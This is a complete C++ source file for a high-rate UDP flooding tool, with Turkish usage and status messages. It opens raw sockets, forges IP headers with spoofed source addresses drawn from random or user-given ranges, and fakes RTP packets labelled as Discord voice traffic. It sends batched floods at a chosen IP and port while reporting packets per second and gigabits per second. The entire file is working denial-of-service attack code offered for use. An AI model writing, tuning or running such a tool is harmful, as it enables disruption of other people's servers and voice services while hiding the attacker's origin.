#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <atomic>
#include <chrono>
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cerrno>
#include <csignal>
#include <cstdint>
#include <string>
#include <vector>
#include <thread>
#include <random>
#include <algorithm>
#include <getopt.h>

static_assert(sizeof(struct iphdr) == 20, "iphdr size");
static_assert(sizeof(struct udphdr) == 8, "udphdr size");

static std::atomic<uint64_t> g_packets{0}, g_bytes{0};
static std::atomic<uint64_t> g_eperm{0}, g_enobufs{0}, g_other{0}, g_partial{0}, g_retry{0};
static std::atomic<bool> g_running{true};

static const int RTP_H = 12;
static const int AEAD  = 16;
static const int BATCH = 8192;
static const int SNDBUF = 64 << 20;
static const int MTU = 1472;

struct size_class { int lo, hi, w; };
static const size_class VOICE[] = {{29, 80, 40}, {120, 400, 40}, {800, 1200, 20}};
static const size_class FILL[]  = {{0, 0, 20}, {8, 64, 30}, {100, 400, 30}, {800, MTU, 20}};

enum work_mode { MODE_VOICE, MODE_FILL };

static std::vector<uint32_t> g_spoof;
static uint32_t g_spoof_mask = 0;

static void on_sigint(int){ g_running.store(false, std::memory_order_relaxed); }

struct wctx {
    sockaddr_in target;
    int core;
    int id;
    int jitter;
    int ttl;
    int dscp;
    work_mode mode;
    const size_class* sizes;
    int nsz;
};

static thread_local std::mt19937 rng{std::random_device{}()};
static inline uint32_t r32(){ return rng(); }
static inline uint16_t r16(){ return (uint16_t)(rng() & 0xFFFF); }
static inline int rr(int lo, int hi){
    if(hi <= lo) return lo;
    return lo + (int)(rng() % (uint32_t)(hi - lo + 1));
}

static inline int pick_size(const size_class* s, int n){
    int tot = 0;
    for(int i = 0; i < n; i++) tot += s[i].w;
    int r = (int)(rng() % (uint32_t)tot);
    int a = 0;
    for(int i = 0; i < n; i++){
        a += s[i].w;
        if(r < a) return rr(s[i].lo, s[i].hi);
    }
    return s[n - 1].lo;
}

// Portable, correct UDP checksum (network byte order aware)
static inline uint16_t udp_csum(const struct iphdr* ip, const struct udphdr* udp, int plen){
    uint32_t sum = 0;
    // pseudo header
    sum += (uint16_t)(ntohl(ip->saddr) >> 16);
    sum += (uint16_t)(ntohl(ip->saddr) & 0xFFFF);
    sum += (uint16_t)(ntohl(ip->daddr) >> 16);
    sum += (uint16_t)(ntohl(ip->daddr) & 0xFFFF);
    sum += (uint16_t)IPPROTO_UDP;
    sum += (uint16_t)(8 + plen);
    // UDP header + payload
    const uint8_t* p = (const uint8_t*)udp;
    int len = 8 + plen;
    for(int i = 0; i + 1 < len; i += 2)
        sum += (uint16_t)((p[i] << 8) | p[i + 1]);
    if(len & 1)
        sum += (uint16_t)(p[len - 1] << 8);
    while(sum >> 16)
        sum = (sum & 0xFFFF) + (sum >> 16);
    uint16_t c = (uint16_t)(~sum);
    return c ? c : 0xFFFF;
}

static void pin(int core){
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(core, &s);
    pthread_setaffinity_np(pthread_self(), sizeof(s), &s);
}

static inline int build(char* buf, size_t bsz, const wctx* c,
                        uint16_t sp, uint16_t seq, uint32_t ts, uint32_t ssrc,
                        int plen, uint16_t ipid){
    int tot = 20 + 8 + plen;
    if((size_t)tot > bsz) return 0;

    auto* ip  = (struct iphdr*)buf;
    auto* udp = (struct udphdr*)(buf + 20);
    char* rtp = buf + 28;

    ip->version  = 4;
    ip->ihl      = 5;
    ip->tos      = (uint8_t)((c->dscp << 2) & 0xFC);
    ip->tot_len  = htons((uint16_t)tot);
    ip->id       = htons(ipid);
    ip->frag_off = htons(0x4000);
    ip->ttl      = (uint8_t)std::max(1, std::min(255, c->ttl + rr(-3, 3)));
    ip->protocol = IPPROTO_UDP;
    ip->saddr    = g_spoof.empty() ? htonl(0x0A000001u | (r32() & 0x00FFFFFFu))
                                   : g_spoof[r32() & g_spoof_mask];
    ip->daddr    = c->target.sin_addr.s_addr;
    ip->check    = 0;

    udp->source = htons(sp);
    udp->dest   = c->target.sin_port;
    udp->len    = htons((uint16_t)(8 + plen));
    udp->check  = 0;

    if(plen > 0){
        if(c->mode == MODE_VOICE){
            rtp[0] = (char)0x80;
            rtp[1] = (char)111; // Discord voice payload type
            *(uint16_t*)(rtp + 2) = htons(seq);
            *(uint32_t*)(rtp + 4) = htonl(ts);
            *(uint32_t*)(rtp + 8) = htonl(ssrc);
            int i = RTP_H;
            for(; i < RTP_H + AEAD && i < plen; i++)
                rtp[i] = (char)(r32() & 0xFF);
            if(plen > RTP_H + AEAD){
                rtp[RTP_H + AEAD] = (char)(0xFC | (r32() & 0x03));
                for(i = RTP_H + AEAD + 1; i < plen; i++)
                    rtp[i] = (char)(r32() & 0xFF);
            }
        } else {
            for(int i = 0; i < plen; i++)
                rtp[i] = (char)(r32() & 0xFF);
        }
    }

    // IP header checksum
    uint32_t ips = 0;
    const uint16_t* iph = (const uint16_t*)ip;
    for(int i = 0; i < 10; i++) ips += ntohs(iph[i]);
    while(ips >> 16) ips = (ips & 0xFFFF) + (ips >> 16);
    ip->check = htons((uint16_t)(~ips));

    udp->check = udp_csum(ip, udp, plen);
    return tot;
}

static void worker(wctx* c){
    pin(c->core);

    int s = socket(AF_INET, SOCK_RAW, IPPROTO_UDP);
    if(s < 0){
        std::fprintf(stderr, "[!] socket: %s (root gerekli)\n", strerror(errno));
        g_running = false;
        return;
    }
    int one = 1;
    if(setsockopt(s, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0){
        std::fprintf(stderr, "[!] IP_HDRINCL: %s\n", strerror(errno));
        close(s);
        g_running = false;
        return;
    }
    int sb = SNDBUF;
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
#ifdef SO_BUSY_POLL
    int bp = 50;
    setsockopt(s, SOL_SOCKET, SO_BUSY_POLL, &bp, sizeof(bp));
#endif
#ifdef SO_PRIORITY
    int pr = 6;
    setsockopt(s, SOL_SOCKET, SO_PRIORITY, &pr, sizeof(pr));
#endif

    const int mt = 20 + 8 + MTU;
    std::vector<char> pool((size_t)BATCH * mt, 0);
    std::vector<struct mmsghdr> msgs(BATCH);
    std::vector<struct iovec> iovs(BATCH);
    std::vector<sockaddr_in> dsts(BATCH);
    std::vector<int> lens(BATCH);

    uint16_t sp  = (uint16_t)(50000 + (r32() % 15536));
    uint16_t sq  = r16();
    uint32_t tsb = r32();
    uint32_t ssrc = r32() | 0x80000000u;

    int cur_batch = BATCH;
    int success_streak = 0;

    while(g_running.load(std::memory_order_relaxed)){
        // build batch
        for(int i = 0; i < cur_batch; i++){
            int pl = pick_size(c->sizes, c->nsz);
            if(c->jitter > 0 && pl > 0){
                pl += rr(-c->jitter, c->jitter);
                if(pl < 0) pl = 0;
                if(pl > MTU) pl = MTU;
            }
            char* buf = pool.data() + (size_t)i * mt;
            int tot = build(buf, mt, c, sp, (uint16_t)(sq + i),
                            tsb + (uint32_t)i * 960u, ssrc, pl, r16());
            lens[i] = tot;
            dsts[i] = c->target;
            iovs[i].iov_base = buf;
            iovs[i].iov_len  = (size_t)tot;
            memset(&msgs[i], 0, sizeof(msgs[i]));
            msgs[i].msg_hdr.msg_name    = &dsts[i];
            msgs[i].msg_hdr.msg_namelen = sizeof(sockaddr_in);
            msgs[i].msg_hdr.msg_iov     = &iovs[i];
            msgs[i].msg_hdr.msg_iovlen  = 1;
        }

        // send with proper partial handling
        int sent = 0;
        bool hit_enobufs = false;
        while(sent < cur_batch && g_running.load(std::memory_order_relaxed)){
            int ret = sendmmsg(s, msgs.data() + sent, cur_batch - sent, 0);
            if(ret > 0){
                uint64_t b = 0;
                for(int k = 0; k < ret; k++)
                    b += lens[sent + k];
                g_packets.fetch_add(ret, std::memory_order_relaxed);
                g_bytes.fetch_add(b, std::memory_order_relaxed);
                sent += ret;
                if(sent < cur_batch)
                    g_partial.fetch_add(1, std::memory_order_relaxed);
            } else if(ret < 0){
                if(errno == EPERM){
                    g_eperm.fetch_add(1, std::memory_order_relaxed);
                } else if(errno == ENOBUFS || errno == EAGAIN){
                    g_enobufs.fetch_add(1, std::memory_order_relaxed);
                    hit_enobufs = true;
                } else {
                    g_other.fetch_add(1, std::memory_order_relaxed);
                }
                g_retry.fetch_add(1, std::memory_order_relaxed);
                // short backoff then retry remaining
                if(hit_enobufs){
                    std::this_thread::sleep_for(std::chrono::microseconds(50));
                }
                // continue trying remaining packets once
                if(sent < cur_batch){
                    ret = sendmmsg(s, msgs.data() + sent, cur_batch - sent, 0);
                    if(ret > 0){
                        uint64_t b = 0;
                        for(int k = 0; k < ret; k++) b += lens[sent + k];
                        g_packets.fetch_add(ret, std::memory_order_relaxed);
                        g_bytes.fetch_add(b, std::memory_order_relaxed);
                        sent += ret;
                    }
                }
                break;
            } else {
                break;
            }
        }

        // adaptive batch size
        if(hit_enobufs){
            success_streak = 0;
            if(cur_batch > 256) cur_batch /= 2;
        } else {
            success_streak++;
            if(success_streak > 80 && cur_batch < BATCH){
                cur_batch = std::min(cur_batch * 2, BATCH);
                success_streak = 0;
            }
        }

        sq  = (uint16_t)(sq + cur_batch);
        tsb = (uint32_t)(tsb + (uint32_t)cur_batch * 960u);
        if((g_packets.load(std::memory_order_relaxed) & 1023) < 6)
            ssrc = r32() | 0x80000000u;
    }
    close(s);
}

static void stats(){
    auto last = std::chrono::steady_clock::now();
    uint64_t lp = 0, lb = 0;
    while(g_running.load(std::memory_order_relaxed)){
        std::this_thread::sleep_for(std::chrono::seconds(1));
        if(!g_running.load(std::memory_order_relaxed)) break;
        auto now = std::chrono::steady_clock::now();
        double dt = std::chrono::duration<double>(now - last).count();
        last = now;
        uint64_t p = g_packets.load(), b = g_bytes.load();
        std::printf("\r[+] %8.0f pps | %6.2f Gbps | %7.2f GB | EPERM=%lu ENOBUFS=%lu other=%lu | retry=%lu partial=%lu   ",
            (p - lp) / dt,
            (b - lb) * 8.0 / dt / 1e9,
            b / 1e9,
            (unsigned long)g_eperm.load(),
            (unsigned long)g_enobufs.load(),
            (unsigned long)g_other.load(),
            (unsigned long)g_retry.load(),
            (unsigned long)g_partial.load());
        std::fflush(stdout);
        lp = p; lb = b;
    }
    std::printf("\n");
}

static bool load_cidr(const std::string& cidr){
    char base[64] = {};
    int pre = -1;
    if(sscanf(cidr.c_str(), "%63[^/]/%d", base, &pre) != 2)
        return false;
    if(pre < 0 || pre > 32)
        return false;
    uint32_t bi = 0;
    if(inet_pton(AF_INET, base, &bi) != 1)
        return false;
    uint32_t host = ntohl(bi);
    uint32_t mask = (pre == 0) ? 0u : (0xFFFFFFFFu << (32 - pre));
    uint32_t net  = host & mask;
    uint32_t bc   = net | ~mask;
    uint64_t count = (uint64_t)bc - net + 1;
    if(count > 1000000ULL){
        std::fprintf(stderr, "[!] CIDR cok genis (max 1M)\n");
        return false;
    }
    g_spoof.clear();
    if(pre >= 31){
        g_spoof.push_back(htonl(net));
        if(pre == 31) g_spoof.push_back(htonl(bc));
    } else {
        for(uint32_t h = net + 1; h < bc; h++)
            g_spoof.push_back(htonl(h));
    }
    if(g_spoof.empty())
        g_spoof.push_back(htonl(net));
    // power-of-two mask for fast index
    size_t n = 1;
    while(n < g_spoof.size()) n <<= 1;
    while(g_spoof.size() < n)
        g_spoof.push_back(g_spoof[0]);
    g_spoof_mask = (uint32_t)(n - 1);
    return true;
}

static void usage(const char* p){
    std::fprintf(stderr,
        "Kullanim: %s -i <ip> -p <port> [-t threads] [-j jitter] [-T ttl] [-d dscp]\n"
        "          [-s cidr] [-m voice|fill|mix]\n", p);
}

int main(int argc, char** argv){
    std::signal(SIGINT, on_sigint);
    std::signal(SIGTERM, on_sigint);
    std::signal(SIGPIPE, SIG_IGN);

    std::string ip, cidr, mode = "mix";
    int port = 0, thr = 0, jit = 16, ttl = 64, dscp = 46;
    int o;
    while((o = getopt(argc, argv, "i:p:t:j:T:d:s:m:h")) != -1){
        switch(o){
            case 'i': ip = optarg; break;
            case 'p': port = std::atoi(optarg); break;
            case 't': thr = std::atoi(optarg); break;
            case 'j': jit = std::atoi(optarg); break;
            case 'T': ttl = std::atoi(optarg); break;
            case 'd': dscp = std::atoi(optarg); break;
            case 's': cidr = optarg; break;
            case 'm': mode = optarg; break;
            case 'h': usage(argv[0]); return 0;
            default: usage(argv[0]); return 1;
        }
    }
    if(ip.empty() || port <= 0 || port > 65535){
        usage(argv[0]);
        return 1;
    }
    sockaddr_in t{};
    t.sin_family = AF_INET;
    if(inet_pton(AF_INET, ip.c_str(), &t.sin_addr) != 1){
        std::fprintf(stderr, "[!] gecersiz IP\n");
        return 1;
    }
    t.sin_port = htons((uint16_t)port);

    if(!cidr.empty()){
        if(!load_cidr(cidr)){
            std::fprintf(stderr, "[!] CIDR gecersiz veya cok genis\n");
            return 1;
        }
        std::printf("[*] spoof: %zu IP yuklendi\n", g_spoof.size());
    }

    int hw = (int)std::thread::hardware_concurrency();
    if(hw <= 0) hw = 4;
    if(thr <= 0) thr = hw * 2;
    if(thr < 4) thr = 4;

    std::printf("[*] %s:%d | threads=%d | batch=%d | sndbuf=%dMB | mod=%s | spoof=%s\n",
        ip.c_str(), port, thr, BATCH, SNDBUF / (1024 * 1024),
        mode.c_str(), g_spoof.empty() ? "off" : "on");

    std::vector<wctx> ctxs(thr);
    std::vector<std::thread> pool;
    for(int i = 0; i < thr; i++){
        ctxs[i].target = t;
        ctxs[i].core   = i % hw;
        ctxs[i].id     = i;
        ctxs[i].jitter = jit;
        ctxs[i].ttl    = ttl;
        ctxs[i].dscp   = dscp;
        if(mode == "fill"){
            ctxs[i].mode = MODE_FILL;
            ctxs[i].sizes = FILL;
            ctxs[i].nsz = sizeof(FILL) / sizeof(FILL[0]);
        } else if(mode == "voice"){
            ctxs[i].mode = MODE_VOICE;
            ctxs[i].sizes = VOICE;
            ctxs[i].nsz = sizeof(VOICE) / sizeof(VOICE[0]);
        } else {
            if(i & 1){
                ctxs[i].mode = MODE_FILL;
                ctxs[i].sizes = FILL;
                ctxs[i].nsz = sizeof(FILL) / sizeof(FILL[0]);
            } else {
                ctxs[i].mode = MODE_VOICE;
                ctxs[i].sizes = VOICE;
                ctxs[i].nsz = sizeof(VOICE) / sizeof(VOICE[0]);
            }
        }
        pool.emplace_back(worker, &ctxs[i]);
    }

    std::thread st(stats);
    for(auto& x : pool) x.join();
    g_running = false;
    st.join();

    std::printf("[*] bitti: %.2f GB | %lu paket\n",
        g_bytes.load() / 1e9, (unsigned long)g_packets.load());
    return 0;
}
